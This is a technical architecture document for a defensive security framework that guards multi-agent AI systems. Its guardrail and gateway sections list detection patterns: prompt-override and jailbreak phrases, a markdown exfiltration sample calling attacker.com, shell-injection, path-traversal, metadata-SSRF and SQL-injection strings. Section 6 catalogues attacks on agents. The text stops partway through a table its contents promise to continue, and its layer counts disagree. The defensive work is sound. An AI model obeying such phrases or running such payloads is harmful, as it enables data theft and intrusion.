# Walmerklx — Cryptographic Security Framework for AI Agents

> **Document Type:** System Architecture & Current-State Technical Reference (`SYSTEM_ARCHITECTURE.md`)  
> **Repository Root:** `o:\PROJECTS\Walmerklx`  
> **Date & Time of Last Update:** October 28, 2026, 10:45:00 IST (2026-10-28T10:45:00+05:30)  
> **Environment:** Python 3.13.14 (CPython, Windows x86_64)  
> **Primary Package:** `walmerklx_system`  
> **Verification Status:** 38/38 End-to-End System Assertions Passing (Scorecard: 100% Healthy); 18/18 ADK Tests Passing; 65/66 Mesh Pytest Suite Passing (Isolated: 66/66; 1 timing-sensitive test under full runner load)  
> **Type Safety:** 0 Static Errors via Pyrefly (`pyrefly check`)  

---

## Table of Contents

1. [System Overview & Core Purpose](#1-system-overview--core-purpose)
2. [Problem Statement & Threat Landscape](#2-problem-statement--threat-landscape)
3. [End-to-End System Architecture](#3-end-to-end-system-architecture)
4. [The 8 Security Mesh Defense Layers](#4-the-8-security-mesh-defense-layers)
   - [4.1 Non-Human Workload Identity (NHI) & PKI](#41-non-human-workload-identity-nhi--pki)
   - [4.2 Token-Bucket Rate Limiter & Runaway Cost Budgeting](#42-token-bucket-rate-limiter--runaway-cost-budgeting)
   - [4.3 Adaptive Circuit Breaker & Loop / Ping-Pong Detector](#43-adaptive-circuit-breaker--loop--ping-pong-detector)
   - [4.4 Model Context Protocol (MCP) Tool Gateway & DIFC Lattice](#44-model-context-protocol-mcp-tool-gateway--difc-lattice)
   - [4.5 DLP & High-Entropy Secret Scrubber](#45-dlp--high-entropy-secret-scrubber)
   - [4.6 Zero-Day Prompt Injection & Jailbreak Guardrails](#46-zero-day-prompt-injection--jailbreak-guardrails)
   - [4.7 Zero-Knowledge Capability Delegation (BN254 / Poseidon)](#47-zero-knowledge-capability-delegation-bn254--poseidon)
   - [4.8 SIEM Telemetry, Semantic Drift & Bayesian Trust Engine](#48-siem-telemetry-semantic-drift--bayesian-trust-engine)
   - [4.9 SOAR Autonomous Self-Healing Response Ladder](#49-soar-autonomous-self-healing-response-ladder)
   - [4.10 WebAssembly Isolated Sandbox (Wasmtime Epoch Interruption)](#410-webassembly-isolated-sandbox-wasmtime-epoch-interruption)
   - [4.11 Tamper-Evident Causal Provenance Merkle DAG & Verifier](#411-tamper-evident-causal-provenance-merkle-dag--verifier)
5. [Autonomous Multi-Agent Swarm Catalog (8 Swarms / 80 Subagents)](#5-autonomous-multi-agent-swarm-catalog-8-swarms--80-subagents)
6. [30-Vector Adversarial Security Catalog & Empirical Benchmark](#6-30-vector-adversarial-security-catalog--empirical-benchmark)
7. [Persistence & Data Engineering (Decisions, DAG & Provenance)](#7-persistence--data-engineering-decisions-dag--provenance)
8. [Client Plane, APIs & Unified Playground Server](#8-client-plane-apis--unified-playground-server)
9. [Technology Stack & Runtime Dependencies](#9-technology-stack--runtime-dependencies)
10. [Repository Structure & File Organization](#10-repository-structure--file-organization)
11. [Operational Runbook & Execution Guide](#11-operational-runbook--execution-guide)
12. [Empirical Verification Results & System Health](#12-empirical-verification-results--system-health)
13. [Operating Boundaries, Technical Risks & Limitations](#13-operating-boundaries-technical-risks--limitations)
14. [The Need of This Software: Architectural Analysis of WalmerklxClient](#14-the-need-of-this-software-architectural-analysis-of-walmerklxclient)

---

## 1. System Overview & Core Purpose

**Walmerklx** (*Workload Authentication, Lattice Security, and Causal Audit Control Toolkit*) is a defense-in-depth zero-trust cryptographic security framework, non-human workload identity (NHI) architecture, and multi-agent governance platform designed specifically for autonomous Multi-Agent Systems (MAS).

As generative AI transitions from single conversational chatbots to autonomous swarms of cooperating subagents interacting over the Model Context Protocol (MCP) and Agent-to-Agent (A2A) protocols, traditional security architectures (such as perimeter firewalls, API gateways, and human-centric OAuth2) fail. Autonomous agents dynamically invoke code actuators, generate runtime tool arguments, negotiate delegations across network boundaries, and read external untrusted data that can alter their internal cognitive goals.

Walmerklx implements **Zero Ambient Authority** for AI workloads:
- Every subagent possesses a distinct cryptographic Non-Human Identity (X.509 certificate and `did:Walmerklx:...` identifier).
- Tool calls and inter-agent transfers are mediated through a **Decentralized Information Flow Control (DIFC)** lattice evaluated using Open Policy Agent (OPA) Rego.
- Delegated sub-tasks require cryptographically bounded, non-fungible capabilities verified via Zero-Knowledge proofs (BN254 curve, Poseidon hash sponge, and Schnorr sigma protocols) to eliminate token replay and scope escalation.
- Cascading agent storms, recursive reflection ping-pong loops, and runaway token expenditures are proactively trapped by token-bucket rate limiters and topological circuit breakers.
- Every decision, tool invocation, and communication hop is logged to an immutable **Causal Provenance Merkle Directed Acyclic Graph (DAG)** with SHA3-256 parent XOR chaining, providing mathematical non-repudiation and immediate tamper detection.

The framework supports both an isolated Sidecar Security Mesh Gateway and an integrated application plane orchestrating **8 production swarms comprising 80 specialized subagents** (10 subagents per swarm) built on the Google Agent Development Kit (ADK).

---

## 2. Problem Statement & Threat Landscape

Traditional microservice security frameworks make core assumptions that are fundamentally violated in autonomous Multi-Agent Systems:

1. **Ambient Authority & Shared Secrets:** Subagents typically operate under a shared system prompt or broad API keys. If a single subagent is prompt-injected, the attacker inherits full database and tool access.
2. **Cascading Failure Meltdowns & Ping-Pong Loops:** Autonomous agents negotiating tasks can enter recursive reflection loops or cyclic delegation storms, generating hundreds of thousands of tokens and exhausting compute quotas within minutes (OWASP ASI08).
3. **Indirect Prompt Injection & Goal Hijacking:** Malicious instructions hidden within processed documents, emails, or web results override system prompts and turn internal agents into hostile insiders (OWASP ASI01 / ASI04).
4. **Tool Misuse & High-Value Actuator Hijacking:** Unsanitized parameters generated by LLM reasoning can execute arbitrary shell commands, SQL injections, path traversals, or illegal financial transfers (OWASP ASI02 / ASI05).
5. **Egress Secret & PII Leakage:** Autonomous completions can inadvertently leak developer API keys, internal credentials, customer credit cards, or protected health records (OWASP ASI07).
6. **Tamperable & Non-Causal Audit Logs:** Standard centralized log sinks (Elasticsearch, CloudWatch) can be rewritten, truncated, or forged, and cannot mathematically prove parent-child message causality during forensic post-mortems.

---

## 3. End-to-End System Architecture

The following diagram illustrates how incoming traffic, autonomous swarms, the Walmerklx security sidecar mesh, and downstream tools/services interact:

```mermaid
flowchart TD
    subgraph ClientPlane [Client & Operational Layer]
        UI[Playground Web UI / Dashboard]
        CLI[Automation Scripts & Attack Runner]
        ExtApp[External API / A2A Client]
    end

    subgraph AppPlane [Application Plane - Google ADK Playground]
        Server[Playground Server :8080]
        Swarms[8 Multi-Agent Swarms / 80 Subagents]
        LLMClient[WalmerklxLLMClient: Gemini & Groq Live Inference]
    end

    subgraph MeshGateway [Walmerklx Zero-Trust Security Mesh :8000]
        Proxy[Security Gateway & Interceptor]
        
        subgraph Layer1to4 [Identity, Rate & Topology]
            NHI[Non-Human Identity PKI & SPIFFE Engine]
            Limiter[Multi-Dim Token Bucket Rate Limiter]
            Breaker[Circuit Breaker & Ping-Pong Loop Detector]
            Shadow[Shadow Agent Discovery Engine]
        end

        subgraph Layer5to8 [Inspection, Lattice & Crypto]
            DLP[DLP & Secret Scrubber]
            Guard[Prompt Guardrails & Jailbreak Traps]
            OPA[OPA Rego DIFC Policy Lattice]
            ZK[Zero-Knowledge BN254 Capability Delegation]
        end

        subgraph Layer9to12 [Telemetry, Response, Sandbox & DAG]
            SIEM[SIEM Telemetry & Bayesian Trust Beta Engine]
            SOAR[SOAR Autonomous Response Ladder]
            WASM[Wasmtime Epoch-Interrupted Sandbox]
            DAG[Causal Provenance Merkle DAG Logger]
        end
    end

    subgraph Persistence [Data & Cryptographic Stores]
        DecisionsDB[(walmerklx_decisions.db - WAL Mode)]
        AuditDB[(Mesh/walmerklx_audit.db - Merkle DAG)]
        ProvDB[(walmerklx_provenance.db)]
        MongoStore[(Optional MongoDB Atlas Lineage)]
        PKICerts[certs/ 92 Workload Identity Bundles]
    end

    UI -->|REST / WS| Server
    CLI -->|Automated Evaluation| Server
    ExtApp -->|MCP JSON-RPC 2.0 / HTTP| Proxy

    Server --> Swarms
    Swarms --> LLMClient
    Swarms -->|Intercept Request| Proxy

    Proxy --> NHI --> Limiter --> Breaker --> Shadow
    Shadow --> DLP --> Guard --> OPA --> ZK
    ZK --> SIEM --> SOAR --> WASM --> DAG

    SOAR -.->|Quarantine / Revoke| DecisionsDB
    SIEM <--> DecisionsDB
    DAG <--> AuditDB
    NHI <--> PKICerts
    Proxy -->|Allowed Execution| Tools[Downstream Actuators & Tool APIs]
```

---

## 4. The 8 Security Mesh Defense Layers

The Zero-Trust Mesh implements twelve interconnected defense subsystems (referred to collectively as the multi-layer security fabric), ensuring that no request or tool execution executes without full validation:

### 4.1 Non-Human Workload Identity (NHI) & PKI
- **Source Files:** [`walmerklx_system/Mesh/src/mesh/identity.py`](file:///o:/PROJECTS/Walmerklx/walmerklx_system/Mesh/src/mesh/identity.py), [`walmerklx_system/Mesh/src/mesh/cert_manager.py`](file:///o:/PROJECTS/Walmerklx/walmerklx_system/Mesh/src/mesh/cert_manager.py), [`walmerklx_system/Mesh/src/mesh/spiffe_cert_manager.py`](file:///o:/PROJECTS/Walmerklx/walmerklx_system/Mesh/src/mesh/spiffe_cert_manager.py)
- **Identity Scheme:** Decentralized Identifiers format `did:Walmerklx:<32_hex_chars>` or `did:Walmerklx:<agent_slug>`.
- **PKI Architecture:** Root CA (`ca_cert.pem`, `ca_key.pem`) managing 92 cryptographically signed X.509 certificate bundles located in `certs/` and cataloged in [`walmerklx_system/certs/registry.json`](file:///o:/PROJECTS/Walmerklx/walmerklx_system/certs/registry.json).
- **SPIFFE/SPIRE Integration:** Supports dynamic SVID issuance over Unix domain sockets (`unix:///tmp/agent.sock`) and Windows named pipes (`npipe:////./pipe/spiffe-workload-api`). When `WALMERKLX_PROD=1` or `SPIFFE_ENFORCE=1`, connection failure immediately halts the process in a strict fail-closed mode. In local development environments, it gracefully falls back to the verified local Root CA.
- **Shadow Agent Discovery:** [`walmerklx_system/Mesh/src/mesh/shadow_discovery.py`](file:///o:/PROJECTS/Walmerklx/walmerklx_system/Mesh/src/mesh/shadow_discovery.py) actively checks incoming sender DIDs against known identities in `registry.json`. Unregistered or spoofed rogue agents are trapped, logged, and rejected with HTTP 403.

### 4.2 Token-Bucket Rate Limiter & Runaway Cost Budgeting
- **Source File:** [`walmerklx_system/Mesh/src/gateway/token_limiter.py`](file:///o:/PROJECTS/Walmerklx/walmerklx_system/Mesh/src/gateway/token_limiter.py)
- **Multi-Dimensional Enforcement:**
  1. **RPM (Requests Per Minute):** Default 120 req/min per agent bucket.
  2. **TPM (Tokens Per Minute):** Default 100,000 prompt+completion tokens per minute.
  3. **Hourly USD Spend Budget:** Default $25.00/hour per agent bucket.
  4. **Runaway Cost Spike Detection:** Tracks rolling 60-second windows. If an agent's token consumption surges by >300% over its historical baseline, a `RunawayCostError` is raised to neutralize algorithmic Denial-of-Wallet attacks.

### 4.3 Adaptive Circuit Breaker & Loop / Ping-Pong Detector
- **Source File:** [`walmerklx_system/Mesh/src/gateway/circuit_breaker.py`](file:///o:/PROJECTS/Walmerklx/walmerklx_system/Mesh/src/gateway/circuit_breaker.py)
- **State Machine:** Three states: `CLOSED` (normal operation), `OPEN` (tripped, fast-failing traffic during cooldown), and `HALF_OPEN` (probing canary traffic).
- **Failure Threshold:** 3 consecutive downstream errors trip the breaker with a default 30-second cooldown.
- **Distributed Call Graph Loop Detection:**
  - **Max Hop Depth:** Rejects chains exceeding 6 hops to prevent recursive call-stack exhaustion.
  - **Ping-Pong Loop Detector:** Tracks bidirectional interaction timestamps between agent pairs `(Agent_A <-> Agent_B)`. If the interaction frequency exceeds 4 roundtrips within a 10-second sliding window, the circuit breaker trips immediately with reason `"Ping-Pong recursion loop detected"`.

### 4.4 Model Context Protocol (MCP) Tool Gateway & DIFC Lattice
- **Source Files:** [`walmerklx_system/Mesh/src/gateway/mcp_gateway.py`](file:///o:/PROJECTS/Walmerklx/walmerklx_system/Mesh/src/gateway/mcp_gateway.py), [`walmerklx_system/Mesh/policies/authorization.rego`](file:///o:/PROJECTS/Walmerklx/walmerklx_system/Mesh/policies/authorization.rego), [`walmerklx_system/Mesh/policies/tool_registry.json`](file:///o:/PROJECTS/Walmerklx/walmerklx_system/Mesh/policies/tool_registry.json)
- **Deep Parameter Validation:** Deep recursive inspection of JSON-RPC 2.0 tool arguments for:
  - OS Command Injection (`|`, `;`, `` ` ``, `$(...)`, `exec`, `system`)
  - Directory Traversal (`../`, `..\`, `/etc/passwd`, `C:\Windows\System32`)
  - Cloud Metadata SSRF (`169.254.169.254`, `metadata.google.internal`)
  - SQL Injection (`UNION SELECT`, `' OR '1'='1`)
- **DIFC Security Lattices:**
  - **Integrity Lattice:** `LOW (1) < MEDIUM (2) < HIGH (3) < CRITICAL (4)`
  - **Secrecy Clearance:** `PUBLIC (1) < INTERNAL (2) < CONFIDENTIAL (3) < RESTRICTED (4)`
  - Evaluated via OPA Rego: low-integrity tainted data cannot flow into high-integrity tools; high-secrecy confidential data cannot be exported to lower-clearance tools.

### 4.5 DLP & High-Entropy Secret Scrubber
- **Source File:** [`walmerklx_system/Mesh/src/security/dlp.py`](file:///o:/PROJECTS/Walmerklx/walmerklx_system/Mesh/src/security/dlp.py)
- **Regex + Checksum Engine:**
  - Cloud API Keys: OpenAI (`sk-...`), Anthropic (`sk-ant-...`), AWS Access (`AKIA...`) and Secret Keys, GitHub tokens, Google API keys (`AIza...`), JWTs, and PEM Private Keys.
  - Regulated PII: Credit cards validated against the **Luhn Checksum Formula** (filtering out false numeric sequences), US SSNs, Medical Record Numbers (MRN/EHR), emails, and phone numbers.
- **Shannon Entropy Analysis:** Computes $H(X) = -\sum P(x) \log_2 P(x)$. Strings with entropy $> 4.5$ across sufficient character lengths trigger high-entropy secret leak warnings.

### 4.6 Zero-Day Prompt Injection & Jailbreak Guardrails
- **Source File:** [`walmerklx_system/Mesh/src/security/guardrails.py`](file:///o:/PROJECTS/Walmerklx/walmerklx_system/Mesh/src/security/guardrails.py)
- **Threat Vector Matching:**
  - Instruction Overrides (`ignore all previous directives`, `disregard instructions`)
  - Developer Jailbreaks (`DAN mode`, `unrestricted mode`, `developer mode active`)
  - System Prompt & Constitution Exfiltration (`reveal system prompt`, `repeat words above`)
  - Markdown Exfiltration (`![leak](https://attacker.com/?key=...)`)
  - Hidden HTML Comment Injection (`<!-- system override ... -->`)
  - Roleplay Actuator Hijacking (`you are now ROOT terminal`)

### 4.7 Zero-Knowledge Capability Delegation (BN254 / Poseidon)
- **Source Files:** [`walmerklx_system/Mesh/src/mesh/zk_delegation.py`](file:///o:/PROJECTS/Walmerklx/walmerklx_system/Mesh/src/mesh/zk_delegation.py), [`walmerklx_system/Mesh/circuits/delegation.circom`](file:///o:/PROJECTS/Walmerklx/walmerklx_system/Mesh/circuits/delegation.circom)
- **Cryptographic Curve:** Alt-BN128 (BN254) elliptic curve ($p = 21888242871839275222246405745257275088548364400416034343698204186575808495617$).
- **Algebraic Hash:** Native Poseidon sponge hash over $\mathbb{F}_p$ ($S$-box $x^5 \pmod p$, $t=5$, $R_f=8$, $R_p=57$).
- **Fiat-Shamir NIZKPoK:** Prover demonstrates knowledge of parent capability secret and nonce satisfying:
  $$C = \text{Poseidon}(\text{parent\_secret}, \text{did\_hash}, \text{perm\_mask}, \text{nonce})$$
  without revealing the secret.
- **Mathematical Attenuation:** Cryptographically enforces bitwise permission restriction:
  $$(\text{delegatee\_mask} \ \& \ \sim\!\text{parent\_mask}) == 0$$
  and temporal non-expansion ($\text{expiry}_{\text{child}} \le \text{expiry}_{\text{parent}}$).

### 4.8 SIEM Telemetry, Semantic Drift & Bayesian Trust Engine
- **Source Files:** [`walmerklx_system/Mesh/src/siem/trust.py`](file:///o:/PROJECTS/Walmerklx/walmerklx_system/Mesh/src/siem/trust.py), [`walmerklx_system/Mesh/src/siem/telemetry.py`](file:///o:/PROJECTS/Walmerklx/walmerklx_system/Mesh/src/siem/telemetry.py)
- **Mathematical Model:** Beta distribution $\text{Beta}(\alpha, \beta)$ updating positive evidence $\alpha$ and negative incident evidence $\beta$:
  $$\mathbb{E}[\text{Trust}] = \frac{\alpha}{\alpha + \beta}$$
- **Persistence:** Real-time state stored in SQLite table `bayesian_trust` (185 tracked agent entities) within `walmerklx_decisions.db`.
- **Semantic Drift Detection:** Computes cosine distance between incoming agent reasoning tokens and the registered semantic domain baseline prompt. Significant semantic drift indicates goal corruption or jailbreak influence.

### 4.9 SOAR Autonomous Self-Healing Response Ladder
- **Source File:** [`walmerklx_system/Mesh/src/soar/response.py`](file:///o:/PROJECTS/Walmerklx/walmerklx_system/Mesh/src/soar/response.py)
- **Response Actions:**
  - `TERMINATE`: Quarantines agent identity and destroys the current Wasm execution store.
  - `RESTRICT`: Quarantines agent and revokes active capability tokens.
  - `ISOLATE`: Quarantines agent, revokes capability, marks provenance tree as tainted, and emits high-severity security DAG events.
  - `MONITOR`: Records warning in audit DAG while permitting low-risk diagnostic traffic.
  - `NONE`: Normal pass-through for compliant traffic.
- **Fast Revocation Index:** Uses an in-memory 64k-bit Bloom Filter ([`walmerklx_system/Mesh/src/mesh/fast_revocation.py`](file:///o:/PROJECTS/Walmerklx/walmerklx_system/Mesh/src/mesh/fast_revocation.py)) backed by SQLite table `revoked_capabilities`, executing negative revocation lookups in $<1\,\mu\text{s}$ without database roundtrips.

### 4.10 WebAssembly Isolated Sandbox (Wasmtime Epoch Interruption)
- **Source File:** [`walmerklx_system/Mesh/src/wasm_sandbox/runner.py`](file:///o:/PROJECTS/Walmerklx/walmerklx_system/Mesh/src/wasm_sandbox/runner.py)
- **Isolation Guarantees:** Zero host imports, no filesystem, no network, and no WASI syscall access. Pure mathematical WebAssembly computation.
- **Epoch Interruption:** Prevents infinite loop execution attacks. An engine timer thread increments epochs every $0.1\,\text{s}$ (configurable). When the module exceeds its deadline, Wasmtime triggers an immediate hardware trap, freeing the host worker thread in under $50\,\text{ms}$.
- **Pre-compiled Modules:** `benign_math.wasm` (228 bytes), `data_filter.wasm` (181 bytes), and `infinite_loop.wasm` (116 bytes) in [`walmerklx_system/Mesh/wasm_modules/`](file:///o:/PROJECTS/Walmerklx/walmerklx_system/Mesh/wasm_modules/).

### 4.11 Tamper-Evident Causal Provenance Merkle DAG & Verifier
- **Source Files:** [`walmerklx_system/Mesh/src/audit/dag_logger.py`](file:///o:/PROJECTS/Walmerklx/walmerklx_system/Mesh/src/audit/dag_logger.py), [`walmerklx_system/Mesh/src/audit/verifier.py`](file:///o:/PROJECTS/Walmerklx/walmerklx_system/Mesh/src/audit/verifier.py)
- **Cryptographic Hash Formula:** Every audit node $v$ computes:
  $$H(v) = \text{SHA3-256}\Big(\text{canonical\_json}(v) \mathbin{\Vert} \bigoplus_{p \in \text{parents}(v)} H(p)\Big)$$
- **Tamper Evidence:** If an attacker modifies even a single character in the SQLite event log or rewrites historical entries, `DAGVerifier.verify_dag()` immediately fails on the corrupted child nodes due to hash cascade desynchronization.
- **Lineage BFS Traversal:** Supports full upstream and downstream causal lineage reconstruction, tracing any exfiltrated data back to its originating agent.

---

## 5. Autonomous Multi-Agent Swarm Catalog (8 Swarms / 80 Subagents)

The Google ADK application plane hosts **8 mission-critical swarms**, each composed of **10 specialized subagents** (80 distinct nodes total):

| Swarm ID | Swarm Name | Primary Mission & Domain | Subagents Count | HITL Checkpoint |
|---|---|---|:---:|---|
| `trifecta_agent` | **Trifecta Educational Swarm** | Adaptive learning curriculum, Presidio PII redaction, diagnostic evaluation, and Socratic study coaching | 10 | `study_plan_approval`: Certified Tutor Sign-Off |
| `finance_agent` | **Finance Quantitative Swarm** | MPT portfolio optimization, AML fraud detection, 95% Daily VaR risk modeling, and capital loss harvesting | 10 | `wealth_advisory`: Executive Wealth Advisor Sign-Off |
| `medical_agent` | **Medical Diagnostic Swarm** | Emergency ESI triage, EHR extraction, ICD-10 differential diagnosis, CYP450 drug interaction, and allergy safety | 10 | `chief_physician_synthesis`: Chief Attending Physician Sign-Off |
| `cyber_defense_agent` | **Cyber Defense & SIEM Swarm** | Protocol telemetry ingest, MITRE ATT&CK correlation, credential replay auditing, and blast radius mapping | 10 | `ciso_approval`: SecOps Lead & CISO Sign-Off |
| `devsecops_agent` | **DevSecOps & Supply Chain Swarm**| SAST code scanning, SBOM CVE audits, secret leak detection, IaC CIS compliance, and OCI container audits | 10 | `sre_approval`: Lead SRE Production Gate Sign-Off |
| `legal_agent` | **Legal & AI Regulatory Swarm** | Contract clause extraction, uncapped liability auditing, EU AI Act & GDPR compliance, and precedent matching | 10 | `general_counsel_approval`: General Counsel Sign-Off |
| `ecommerce_agent` | **E-Commerce Supply Chain Swarm** | Seasonal demand forecasting, EOQ inventory runway optimization, freight rate modeling, and ESG carbon tracking | 10 | `vp_operations_approval`: VP Operations Capital Gate Sign-Off |
| `smart_city_agent` | **Smart City Grid & Transit Swarm** | SCADA electrical grid frequency balancing, arterial traffic signal optimization, EPA AQI tracking, and 911 routing | 10 | `commissioner_approval`: City Commissioner Sign-Off |

### Complete Subagent Roster (10 per Swarm)

#### 1. Trifecta Educational Swarm (`agents/trifecta_agent/`)
1. `parse_input`: Extracts learning topic, difficulty level, and user intent.
2. `security_checkpoint`: Anonymizes PII (SSN, Email, Phone) and checks prompt injection.
3. `prerequisite_evaluator`: Evaluates foundational knowledge and conceptual gaps.
4. `cognitive_load_balancer`: Calibrates working memory strain and pacing.
5. `quiz_agent`: Delivers multiple-choice questions and grades answers.
6. `pedagogical_coach`: Provides Socratic conceptual feedback and remediation tips.
7. `weakness_tracker`: Calculates subtopic mastery scores and priority vectors.
8. `spaced_repetition_planner`: Computes Ebbinghaus decay intervals and recall milestones.
9. `study_plan_generator`: Synthesizes personalized 7-day study curriculum.
10. `study_plan_approval` *(HITL)*: Mandatory human educator certification before issuance.

#### 2. Finance Quantitative Swarm (`agents/finance_agent/`)
1. `transaction_analyzer`: Parses asset allocations, cash flow statements, and trade ledgers.
2. `fraud_detector`: Evaluates offshore transaction velocity, suspicious transfers, and AML risk.
3. `credit_evaluator`: Assesses balance sheet solvency, debt coverage, and margin authorization.
4. `portfolio_optimizer`: Solves Modern Portfolio Theory (MPT) asset weights maximizing Sharpe ratio.
5. `market_sentiment`: Forecasts macroeconomic regimes and VIX volatility indicators.
6. `risk_assessment`: Computes 95% Daily Value-at-Risk (VaR) and crisis stress test drawdowns.
7. `tax_loss_harvester`: Spots tax-lot loss harvesting and wash-sale replacements.
8. `liquidity_stress_tester`: Simulates redemption shock runs and collateral haircut resilience.
9. `regulatory_compliance`: Verifies SEC Reg BI, KYC guidelines, and suitability rules.
10. `wealth_advisory` *(HITL)*: Executive wealth advisory plan sign-off authorization.

#### 3. Medical Diagnostic Swarm (`agents/medical_agent/`)
1. `symptom_triage`: Scores Emergency Severity Index (ESI 1-5) and red-flag symptoms.
2. `history_extractor`: Extracts EHR medical history, metabolic risks, and family hereditary risks.
3. `differential_diagnosis`: Computes ranked differential diagnoses with ICD-10 codes.
4. `biomarker_lab`: Audits cardiac enzymes (Troponin I), renal function, and electrolytes.
5. `imaging_analysis`: Interprets chest X-Ray and imaging findings for cardiopulmonary anomalies.
6. `drug_interaction`: Cross-references CYP450 enzyme metabolism conflicts and contraindications.
7. `allergy_safety`: Screens drug allergens (e.g., penicillin beta-lactam) for anaphylaxis risks.
8. `clinical_guidelines`: Matches presentation against AHA/ACC and NICE clinical pathways.
9. `treatment_planner`: Constructs pharmacotherapy dosages, nursing telemetry, and monitoring orders.
10. `chief_physician_synthesis` *(HITL)*: Mandatory attending physician sign-off.

#### 4. Cyber Defense & SIEM Swarm (`agents/cyber_defense_agent/`)
1. `telemetry_ingest`: Normalizes network events, parses protocols, and extracts IOCs.
2. `threat_correlator`: Correlates MITRE ATT&CK signatures, CVE vulnerabilities, and APT patterns.
3. `anomaly_detector`: Calculates statistical anomaly standard deviations and kill-chain phases.
4. `credential_auditor`: Audits bearer tokens, replay nonces, and client certificate bindings.
5. `blast_radius_tracer`: Traces downstream mesh reachability and critical data asset exposure.
6. `policy_evaluator`: Evaluates OPA Rego policy rules and cryptographic DID validity.
7. `exploit_contextualizer`: Assesses real-time CVSS 3.1 scores and weaponization status.
8. `forensic_collector`: Preserves tamper-evident Merkle hash chain-of-custody artifacts.
9. `soar_responder`: Formulates firewall packet drops, token revocations, and DID quarantines.
10. `ciso_approval` *(HITL)*: Mandatory SecOps lead/CISO approval before network containment.

#### 5. DevSecOps & Supply Chain Swarm (`agents/devsecops_agent/`)
1. `sast_scanner`: Performs static code syntax and vulnerability analysis across repository files.
2. `sbom_vulnerability`: Audits installed dependencies and CVE records via `importlib.metadata`.
3. `secret_leak_detector`: Scans code and configurations for high-entropy secrets and keys.
4. `license_compliance_checker`: Validates open-source package licenses against commercial standards.
5. `iac_compliance`: Validates Terraform and Kubernetes manifests against CIS benchmarks.
6. `container_layer_auditor`: Inspects container image layers, UID permissions, and SHA-256 digests.
7. `provenance_verifier`: Verifies SLSA builder attestations and cryptographic image signatures.
8. `dast_api_fuzzer`: Simulates dynamic HTTP/REST fuzzing and exception resilience.
9. `release_synthesizer`: Synthesizes release risk scores and automated blue/green rollback plans.
10. `sre_approval` *(HITL)*: Mandatory SRE approval before promoting container to production.

#### 6. Legal & AI Regulatory Swarm (`agents/legal_agent/`)
1. `clause_extractor`: Extracts contract terms, indemnities, data rights, and governing laws.
2. `risk_analyzer`: Identifies uncapped liabilities and unilateral indemnification risks.
3. `liability_cap_evaluator`: Audits aggregate liability caps, gross negligence carveouts, and super-caps.
4. `privacy_auditor`: Audits telemetry flows against EU AI Act and GDPR Article 28 data transfer rules.
5. `ip_ownership_auditor`: Verifies ownership rights of AI-generated assets and model training rights.
6. `sla_termination_checker`: Audits service uptime guarantees, cure periods, and convenience exits.
7. `precedent_matcher`: Compares clauses to corporate legal playbooks and past contract terms.
8. `jurisdiction_enforceability`: Assesses governing law, arbitration venues, and cross-border enforceability.
9. `advisory_synthesizer`: Synthesizes formal legal memoranda and negotiation counter-proposals.
10. `general_counsel_approval` *(HITL)*: Mandatory General Counsel sign-off before contract execution.

#### 7. E-Commerce Supply Chain Swarm (`agents/ecommerce_agent/`)
1. `demand_forecaster`: Forecasts SKU consumer velocity, seasonal spikes, and demand trends.
2. `inventory_optimizer`: Computes Economic Order Quantity (EOQ) and stockout runway calculations.
3. `supplier_risk_auditor`: Evaluates maritime shipping chokepoints, port delays, and tariff volatility.
4. `warehouse_capacity_planner`: Assesses 3PL fulfillment utilization and pallet bay ceilings.
5. `freight_rate_optimizer`: Compares carrier freight costs across ocean, air express, and rail.
6. `dynamic_pricer`: Evaluates gross margins against price elasticity and competitor benchmarks.
7. `channel_allocation_balancer`: Balances replenishment inventory across DTC, marketplace, and wholesale.
8. `esg_carbon_auditor`: Audits freight transport carbon footprint and eco-packaging compliance.
9. `order_synthesizer`: Compiles multi-supplier purchase orders and projected gross profit models.
10. `vp_operations_approval` *(HITL)*: Mandatory VP Operations sign-off before issuing purchase orders.

#### 8. Smart City Grid & Transit Swarm (`agents/smart_city_agent/`)
1. `grid_balancer`: Evaluates electrical AC power grid droop equations ($f = 60.00 - 0.0001 \times (P - 800)$).
2. `traffic_optimizer`: Adjusts arterial signal timings based on radar traffic density indices.
3. `environmental_monitor`: Classifies air quality sensor readings against standard EPA AQI thresholds.
4. `water_drainage_auditor`: Tracks storm retention reservoirs, pump stations, and drainage margins.
5. `public_transit_coordinator`: Synchronizes bus rapid transit and light rail headways.
6. `public_safety_dispatch`: Prioritizes 911 dispatch response and emergency resource positioning.
7. `emergency_router`: Preempts traffic lights along first-responder green-wave corridors.
8. `structural_sensor_monitor`: Monitors bridge strain deflection, tunnel ventilation, and road sensors.
9. `municipal_synthesizer`: Synthesizes utility load shifting plans and public safety alerts.
10. `commissioner_approval` *(HITL)*: Mandatory City Commissioner sign-off before public broadcasts.

---

## 6. 30-Vector Adversarial Security Catalog & Empirical Benchmark

Walmerklx maintains a benchmark library of **30 distinct scenarios** defined in [`walmerklx_system/attacks/attack_definitions.py`](file:///o:/PROJECTS/Walmerklx/walmerklx_system/attacks/attack_definitions.py), mapped to the OWASP Top 10 for Agentic AI (ASI01–ASI10) and the MITRE ATLAS matrix:

| Attack ID | Scenario Name | OWASP / MITRE Category | Target Domain | Defense Mechanism | Impact Prevented |
|---|---|---|---|---|:---:|
| `CTL-001` | Benign Operational Request | Baseline Operational Control | Educational & General | Pass-through (0.0% False Positive) | $0 (Normal) |
| `ATK-001` | Cascading Prompt Injection & Worm | ASI01 / ASI08 / AML.T0051 | Multi-Agent Swarms | PromptGuardrail & Interceptor | $75,000 |
| `ATK-002` | Confused Deputy Exfiltration | ASI03 / ASI02 / AML.T0025 | Database & Identity | CapabilityManager & OPA Lattice | $120,000 |
| `ATK-003` | Lateral Movement & MCP Pivot | ASI07 / AML.T0096 | Service Mesh & MCP | Non-Human Identity & PeerRegistry | $250,000 |
| `ATK-004` | Obfuscated High-Entropy Injection | ASI01 / AML.T0054 | Cross-Domain LLM | Shannon Entropy & Presidio Scrubber | $45,000 |
| `ATK-005` | Actuator Command Injection | ASI02 / ASI05 | Infrastructure Tools | MCP Gateway Deep Parameter Scanner | $180,000 |
| `ATK-006` | Forged Nonce Capability Escalation | ASI03 / ASI07 | Cryptographic Mesh | ZK Proof Nonce & Merkle Verifier | $90,000 |
| `ATK-007` | Wasm Sandbox Infinite Loop DoS | ASI05 / AML.T0029 | Computing Sandbox | Wasmtime Epoch-Interruption Trap | $35,000 |
| `ATK-008` | Causal DAG History Tampering | ASI06 / AML.T0037 | Audit & Compliance | DAGVerifier SHA3-256 XOR Cascade | $150,000 |
| `ATK-009` | A2A Identity Spoofing & Replay | ASI07 / AML.T0088 | Inter-Agent RPC | X.509 PKI & Nonce Cache Tracker | $110,000 |
